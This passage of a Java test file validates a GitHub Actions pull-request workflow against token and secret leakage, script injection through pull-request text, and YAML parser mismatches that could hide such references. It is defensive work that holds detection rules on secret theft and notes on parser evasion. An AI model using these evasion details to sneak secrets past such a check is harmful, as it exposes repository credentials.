            boolean inBlock = block >= 0 && (line.isBlank() || indent(line) > block);
            String marker = line.strip();
            if (marker.equals("---") || marker.equals("...")) {
                return at + " is " + marker + (indent(line) == 0 ? ", where GitHub's YAML reader ends the document; the check's reader drops the line and reads on: take it out"
                        : inBlock ? ", which the check's reader drops also inside a | or > block, where GitHub keeps it as a line of the text: write that line "
                                + "otherwise, as printf '%s\\n' '" + marker + "'"
                        : ", which the check's reader drops and GitHub does not: take it out");
            }
            if (inBlock) continue;
            block = -1;
            if (marker.startsWith("#")) continue;
            int quote = line.indexOf('"');
            if (quote >= 0 && line.indexOf('\\', quote) > quote) {
                return at + " holds a backslash after a double quote, outside a | or > block. In a double-quoted value GitHub decodes escapes (\\x74 is t); the "
                        + "check's reader turns \\n and \\t into characters and drops the backslash of any other, and the check does not tell such a value from "
                        + "other text of the line, also a value in single quotes or a comment: write the value in a | block, or the line without a backslash";
            }
            if (opensQuote(line)) {
                return at + " opens a value in quotes that does not close on that line. GitHub reads such a value on over the next lines, also a line that "
                        + "starts with #, which the check's reader takes as a comment: keep a value in quotes on one line, or write it as a | block";
            }
            Matcher m = BLOCK.matcher(line);
            if (m.matches()) block = m.start("key");
        }
        return null;
    }

    // Whether a key or a value in quotes opens on the line and does not close on it. In single quotes '' is one '; in double quotes \ escapes.
    static boolean opensQuote(String line) {
        int n = line.length(), i = 0;
        while (true) {
            while (i < n && line.charAt(i) == ' ') i++;
            if (i < n && line.charAt(i) == '-' && (i + 1 == n || line.charAt(i + 1) == ' ')) i++;
            else break;
        }
        for (boolean key = true; i < n; key = false) {
            while (i < n && (line.charAt(i) == '&' || line.charAt(i) == '!')) {
                while (i < n && line.charAt(i) != ' ') i++;
                while (i < n && line.charAt(i) == ' ') i++;
            }
            if (i >= n) return false;
            char q = line.charAt(i);
            int j = i + 1;
            if (q != '"' && q != '\'') {
                if (!key || q == '[' || q == '{') return false;
                for (; j < n; j++) {
                    char c = line.charAt(j);
                    if (c == '#' && line.charAt(j - 1) == ' ') return false;
                    if (c == ':' && (j + 1 == n || line.charAt(j + 1) == ' ')) break;
                }
                if (j >= n) return false;
                i = j + 1;
                while (i < n && line.charAt(i) == ' ') i++;
                continue;
            }
            for (; j < n; j++) {
                char c = line.charAt(j);
                if (q == '"' && c == '\\') j++;
                else if (c == q && q == '\'' && j + 1 < n && line.charAt(j + 1) == '\'') j++;
                else if (c == q) break;
            }
            if (j >= n) return true;
            int k = j + 1;
            while (k < n && line.charAt(k) == ' ') k++;
            if (!key || k >= n || line.charAt(k) != ':' || (k + 1 < n && line.charAt(k + 1) != ' ')) return false;
            i = k + 1;
            while (i < n && line.charAt(i) == ' ') i++;
        }
        return false;
    }

    // The file's text as written, comments too, against the kit's reading of it: each place in the text that names a secret, the whole github context,
    // the token, GH_TOKEN or GITHUB_TOKEN, or the pull request's text, is marked in a copy of the text, and the copy is read again to see where the
    // check's reader puts it. A name that the reader puts nowhere (a comment, a line it drops, a value it reads otherwise than GitHub) is a fault, as is one
    // that it puts where the rules give it no place. The first fault, or null.
    static String textFault(Flow f) {
        String text = String.join("\n", f.raw());
        Matcher m = SECRETS.matcher(text);
        if (m.find()) return line(text, m.start()) + " names the secrets (" + m.group() + "): no part of the file may, not even a comment. Take it out, or reword the comment";
        for (int[] span : rawExpressions(text)) {
            String e = text.substring(span[0], span[1]);
            if (CONTEXT.matcher(LITERAL.matcher(e).replaceAll("''")).find()) {
                return line(text, span[0]) + " hands over the whole github context, which holds the token (as toJSON(github), github.*, github[...]), in an expression "
                        + "or in a comment: name the one property a step needs, as github.event.pull_request.number, and reword a comment";
            }
        }
        m = TOKEN.matcher(text);
        while (m.find()) {
            String place = place(f, text, m.start());
            if (!(FETCH_TOKEN.equals(place) && lineAt(text, m.start()).strip().equals(TOKEN_LINE))) {
                return line(text, m.start()) + " names the token (" + m.group().replaceAll("\\s+", " ") + ")" + read(place) + ": only the line " + TOKEN_LINE
                        + " in the env of the report job's first step may. Take it out, or reword the comment";
            }
        }
        m = TOKEN_NAME.matcher(text);
        while (m.find()) {
            String place = place(f, text, m.start());
            boolean report = place != null && place.startsWith("/jobs/" + REPORT + "/") && !place.startsWith("/jobs/" + REPORT + "/runs-on")
                    && !place.equals("key " + FETCH_TOKEN);
            if (place == null || report) {
                return line(text, m.start()) + " names " + m.group() + read(place) + ": in the report job only the line " + TOKEN_LINE + " of its first step and its "
                        + "runs-on may. Take it out, or reword the comment";
            }
        }
        m = PR_TEXT.matcher(text);
        while (m.find()) {
            String place = place(f, text, m.start());
            if (place == null || !place.matches(".*/env/[A-Za-z_][A-Za-z0-9_]*")) {
                return line(text, m.start()) + " names the pull request's text or title (" + m.group().replaceAll("\\s+", " ") + ")" + read(place) + ", not as a value "
                        + "of an env: give it to a step only as NAME: ${{ github.event.pull_request.body }} in the step's env, and reword a comment";
            }
        }
        return null;
    }

    private static String read(String place) {
        return place == null ? ", where the check's YAML reader reads nothing (a comment, a line it drops, or a value it reads otherwise than GitHub)"
                : ", which the check's YAML reader reads as " + place;
    }

    // Where the check's reader puts the text at this offset: the path of the value that holds it, "key " and the path of a key, or null.
    private static String place(Flow f, String text, int at) {
        String mark = "sdlcmark";
        while (text.contains(mark)) mark += "x";
        Object doc;
        try {
            doc = Yaml.parse(text.substring(0, at) + mark + text.substring(at));
        } catch (IllegalArgumentException e) {
            return null;
        }
        return find(doc, "", mark);
    }

    private static String find(Object node, String path, String mark) {
        if (node instanceof Map<?, ?> m) {
            for (Map.Entry<?, ?> e : m.entrySet()) {
                String key = String.valueOf(e.getKey());
                if (key.contains(mark)) return "key " + path + "/" + key.replace(mark, "");
                String in = find(e.getValue(), path + "/" + key, mark);
                if (in != null) return in;
            }
        } else if (node instanceof List<?> l) {
            for (int i = 0; i < l.size(); i++) {
                String in = find(l.get(i), path + "/" + i, mark);
                if (in != null) return in;
            }
        } else if (node != null && String.valueOf(node).contains(mark)) {
            return path;
        }
        return null;
    }

    // The text of each expression as GitHub reads it, from ${{ to the first }} outside a 'string' (to the end of the text when there is none), over
    // lines and in comments too; and the value of each line if: (with the lines of its block), an expression without braces.
    private static List<int[]> rawExpressions(String text) {
        List<int[]> out = new ArrayList<>();
        for (int start = text.indexOf("${{"); start >= 0; start = text.indexOf("${{", start)) {
            int i = start + 3;
            boolean string = false;
            for (; i < text.length() && (string || !text.startsWith("}}", i)); i++) if (text.charAt(i) == '\'') string = !string;
            out.add(new int[] {start + 3, i});
            start = i;
        }
        String[] lines = text.split("\n", -1);
        for (int n = 0, at = 0; n < lines.length; at += lines[n].length() + 1, n++) {
            Matcher m = IF_LINE.matcher(lines[n]);
            if (!m.matches()) continue;
            int end = at + lines[n].length();
            if (m.group(1).strip().matches("[|>][-+0-9]*(\\s+#.*)?")) {
                for (int k = n + 1; k < lines.length && (lines[k].isBlank() || indent(lines[k]) > indent(lines[n])); k++) end += lines[k].length() + 1;
            }
            out.add(new int[] {at + m.start(1), end});
        }
        return out;
    }

    private static String line(String text, int at) {
        return "line " + (text.substring(0, at).chars().filter(c -> c == '\n').count() + 1);
    }

    private static String lineAt(String text, int at) {
        int start = text.lastIndexOf('\n', at - 1) + 1, end = text.indexOf('\n', at);
        return text.substring(start, end < 0 ? text.length() : end);
    }

    private static boolean noSecrets(Flow f) {
        for (Object j : jobs(f).values()) if (Json.map(j).containsKey("secrets")) return false;
        if (expressionKey(f.doc())) return false;
        boolean fetch = fetchFirst(f);
        List<String[]> strings = new ArrayList<>();
        strings(f.doc(), "", strings);
        for (String[] kv : strings) {
            for (String e : expressions(kv[0], kv[1])) {
                if (fetch && kv[0].equals(FETCH_TOKEN) && e.strip().equals("github.token")) continue;
                if (SECRETS.matcher(e).find() || TOKEN.matcher(e).find() || CONTEXT.matcher(LITERAL.matcher(e).replaceAll("''")).find()) return false;
            }
        }
        return true;
    }

    // The report job reads the reviews from the host with the token, so its first step may hold it as GH_TOKEN: only where that step is a script
    // that runs before the checkout, so that nothing of the pull request is on disk while the token is, and nothing else of the job names a token.
    // Its runs-on is left out here: it is the team's, and its labels are names of runners; an expression in it is still read by noSecrets.
    private static boolean fetchFirst(Flow f) {
        List<Map<String, Object>> steps = steps(f, REPORT);
        if (steps.isEmpty() || !steps.get(0).containsKey("run") || steps.get(0).containsKey("uses")) return false;
        boolean checkout = false;
        for (int i = 1; i < steps.size(); i++) checkout |= String.valueOf(steps.get(i).getOrDefault("uses", "")).startsWith("actions/checkout@");
        if (!checkout) return false;
        Map<String, Object> rest = Json.map(copy(job(f, REPORT)));
        rest.remove("runs-on");
        Map<String, Object> first = Json.map(Json.list(rest.get("steps")).get(0));
        if (first.get("env") instanceof Map<?, ?> env) Json.map(env).remove("GH_TOKEN");
        return !namesToken(rest);
    }

    private static boolean expressionKey(Object node) {
        if (node instanceof Map<?, ?> m) return m.entrySet().stream().anyMatch(e -> String.valueOf(e.getKey()).contains("${{") || expressionKey(e.getValue()));
        return node instanceof List<?> l && l.stream().anyMatch(PrWorkflowTests::expressionKey);
    }

    private static boolean namesToken(Object node) {
        if (node instanceof Map<?, ?> m) {
            for (Map.Entry<?, ?> e : m.entrySet()) if (namesToken(String.valueOf(e.getKey())) || namesToken(e.getValue())) return true;
            return false;
        }
        if (node instanceof List<?> l) return l.stream().anyMatch(PrWorkflowTests::namesToken);
        return node != null && (TOKEN_NAME.matcher(String.valueOf(node)).find() || TOKEN.matcher(String.valueOf(node)).find());
    }

    // The expressions of a value: each ${{ }} in it, or the whole of an if written without one. Each is read twice: to the first }}, and as
    // GitHub reads it, to the first }} outside a 'string' (to the end of the value when there is none).
    private static List<String> expressions(String key, String value) {
        List<String> out = new ArrayList<>();
        Matcher m = EXPRESSION.matcher(value);
        while (m.find()) out.add(m.group(1));
        if (out.isEmpty() && key.endsWith("/if")) out.add(value);
        for (int start = value.indexOf("${{"); start >= 0; start = value.indexOf("${{", start)) {
            int i = start + 3;
            boolean string = false;
            for (; i < value.length() && (string || !value.startsWith("}}", i)); i++) if (value.charAt(i) == '\'') string = !string;
            out.add(value.substring(start + 3, i));
            start = i;
        }
        return out;
    }

    private static boolean hostFetch(Flow f) {
        List<Map<String, Object>> steps = steps(f, REPORT);
        return !steps.isEmpty() && "true".equals(steps.get(0).get("continue-on-error"))
                && job(f, REPORT).get("permissions") instanceof Map<?, ?> p && "read".equals(p.get("pull-requests"));
    }

    private static boolean testsCheckout(Flow f) {
        List<Map<String, Object>> checkouts = uses(f, TESTS, "actions/checkout@");
        return !checkouts.isEmpty() && checkouts.stream().allMatch(s -> "false".equals(with(s).get("persist-credentials")));
    }

    private static boolean uploadsAlways(Flow f) {
        List<Map<String, Object>> uploads = uses(f, TESTS, "actions/upload-artifact@");
        return !uploads.isEmpty() && uploads.stream().allMatch(s -> String.valueOf(s.get("if")).contains("always()"));
    }

    private static boolean gated(Flow f) {
        List<Map<String, Object>> steps = steps(f, TESTS);
        if (steps.isEmpty()) return false;
        for (Map<String, Object> s : steps) {
            boolean must = s.containsKey("run") || String.valueOf(s.getOrDefault("uses", "")).startsWith("actions/upload-artifact@");
            if (must && !waits(s.get("if"))) return false;
        }
        return true;
    }

    // The condition holds the wait for SDLC_IMAGE as one of the parts it joins with &&, and joins nothing with || at its top.
    static boolean waits(Object condition) {
        if (condition == null) return false;
        String c = String.valueOf(condition).strip();
        if (c.startsWith("${{") && c.endsWith("}}") && c.indexOf("${{", 3) < 0) c = c.substring(3, c.length() - 2);
        List<String> parts = new ArrayList<>();
        int depth = 0, start = 0;
        char quote = 0;
        for (int i = 0; i < c.length(); i++) {
            char ch = c.charAt(i);
            if (quote != 0) {
                if (ch == quote) quote = 0;
            } else if (ch == '\'' || ch == '"') {
                quote = ch;
            } else if (ch == '(') {
                depth++;
            } else if (ch == ')') {
                depth--;
            } else if (depth == 0 && c.startsWith("||", i)) {
                return false;
            } else if (depth == 0 && c.startsWith("&&", i)) {
                parts.add(c.substring(start, i));
                start = i + 2;
                i++;
            }
        }
        parts.add(c.substring(start));
        return parts.stream().anyMatch(p -> p.replaceAll("\\s+", "").equals(GATE));
    }

    private static boolean pinnedActions(Flow f) {
        List<String> all = new ArrayList<>();
        for (Map.Entry<String, Object> j : jobs(f).entrySet()) {
            Object reusable = Json.map(j.getValue()).get("uses");
            if (reusable != null) all.add(String.valueOf(reusable));
            for (Map<String, Object> s : steps(f, j.getKey())) if (s.containsKey("uses")) all.add(String.valueOf(s.get("uses")));
        }
        if (all.isEmpty() || !all.stream().allMatch(u -> PINNED.matcher(u).matches())) return false;
        return f.raw().stream().filter(l -> USES_LINE.matcher(l).matches()).allMatch(l -> VERSION.matcher(l).matches());
    }

    private static boolean bodyThroughEnv(Flow f) {
        List<String[]> strings = new ArrayList<>();
        strings(f.doc(), "", strings);
        for (String[] kv : strings) {
            String key = kv[0], value = kv[1];
            if (key.endsWith("/run") && value.contains("${{")) return false;
            if ((value.contains("pull_request.body") || value.contains("pull_request.title")) && !key.matches(".*/env/[A-Za-z_][A-Za-z0-9_]*")) return false;
        }
        return true;
    }

    // The SHA-256 of the report job's canonical form: every key but runs-on, keys in order, line ends as \n.
    static String reportDigest(Flow f) {
        Map<String, Object> job = Json.map(copy(job(f, REPORT)));
        job.remove("runs-on");
        try {
            byte[] sum = MessageDigest.getInstance("SHA-256").digest(canonical(job).getBytes(StandardCharsets.UTF_8));
            return HexFormat.of().formatHex(sum);
        } catch (NoSuchAlgorithmException e) {
            throw new IllegalStateException(e);
        }
    }

    static String canonical(Object o) {
        if (o instanceof Map<?, ?> m) {
            Map<String, Object> sorted = new TreeMap<>();
            m.forEach((k, v) -> sorted.put(String.valueOf(k), v));
            List<String> parts = new ArrayList<>();
            sorted.forEach((k, v) -> parts.add(Json.quote(k) + ":" + canonical(v)));
            return "{" + String.join(",", parts) + "}";
        }
        if (o instanceof List<?> l) {
            List<String> parts = new ArrayList<>();
            for (Object v : l) parts.add(canonical(v));
            return "[" + String.join(",", parts) + "]";
        }
        return o == null ? "null" : Json.quote(String.valueOf(o).replace("\r\n", "\n").replace('\r', '\n'));
    }

    // Every string of the document with its path, list items as their index: /jobs/report/steps/3/env/SDLC_PR_BODY.
    private static void strings(Object node, String path, List<String[]> out) {
        if (node instanceof Map<?, ?> m) for (Map.Entry<?, ?> e : m.entrySet()) strings(e.getValue(), path + "/" + e.getKey(), out);
        else if (node instanceof List<?> l) for (int i = 0; i < l.size(); i++) strings(l.get(i), path + "/" + i, out);
        else if (node != null) out.add(new String[] {path, String.valueOf(node)});
    }

    private static Map<String, Object> jobs(Flow f) {
        return Json.map(f.doc().get("jobs"));
    }

    private static Map<String, Object> job(Flow f, String name) {
        return Json.map(jobs(f).get(name));
    }

    private static List<Map<String, Object>> steps(Flow f, String job) {
        List<Map<String, Object>> out = new ArrayList<>();
        for (Object s : Json.list(job(f, job).get("steps"))) out.add(Json.map(s));
        return out;
    }

    private static List<Map<String, Object>> uses(Flow f, String job, String action) {
        return steps(f, job).stream().filter(s -> String.valueOf(s.getOrDefault("uses", "")).startsWith(action)).toList();
    }

    // The first step of the job that uses the action; with null, the step that runs the tool.
    private static Map<String, Object> step(Flow f, String job, String action) {
        for (Map<String, Object> s : steps(f, job)) {
            if (action == null ? String.valueOf(s.getOrDefault("run", "")).contains("docker run") : String.valueOf(s.getOrDefault("uses", "")).startsWith(action)) return s;
        }
        throw new IllegalStateException("no such step in " + job);
    }

    private static Map<String, Object> with(Map<String, Object> step) {
        Object w = step.get("with");
        if (!(w instanceof Map<?, ?>)) throw new IllegalStateException("the step has no with");
        return Json.map(w);
    }

    private static Map<String, Object> env(Map<String, Object> step) {
        Object e = step.get("env");
        if (!(e instanceof Map<?, ?>)) throw new IllegalStateException("the step has no env");
        return Json.map(e);
    }

    private static Object copy(Object o) {
        if (o instanceof Map<?, ?> m) {
            Map<String, Object> c = new LinkedHashMap<>();
            m.forEach((k, v) -> c.put(String.valueOf(k), copy(v)));
            return c;
        }
        if (o instanceof List<?> l) {
            List<Object> c = new ArrayList<>();
            for (Object v : l) c.add(copy(v));
            return c;
        }
        return o;
    }
}
